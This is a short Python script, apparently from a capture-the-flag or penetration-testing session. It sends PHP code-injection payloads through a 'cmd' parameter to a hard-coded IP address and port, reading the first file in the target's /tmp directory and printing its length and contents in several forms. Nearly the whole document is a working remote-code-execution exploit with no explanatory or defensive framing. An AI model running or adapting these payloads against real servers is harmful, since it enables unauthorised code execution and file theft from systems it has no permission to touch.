import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v,label):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    print(f"[{label}] OUT> "+repr(b.split(b"?>")[-1][:160]))

# 长度三法器: strlen / 方括号夹 / var_dump
run("print(strlen(file_get_contents(glob('/tmp/*')[0])))?>x",     "strlen(file) = ?")
run("var_dump(file_get_contents(glob('/tmp/*')[0]))?>x",          "var_dump(file)")
run("print('['.file_get_contents(glob('/tmp/*')[0]).']')?>x",     "bracket-wrapped")
run("print(join(chr(124),str_split(file_get_contents(glob('/tmp/*')[0]))))?>x", "char-by-char with |")
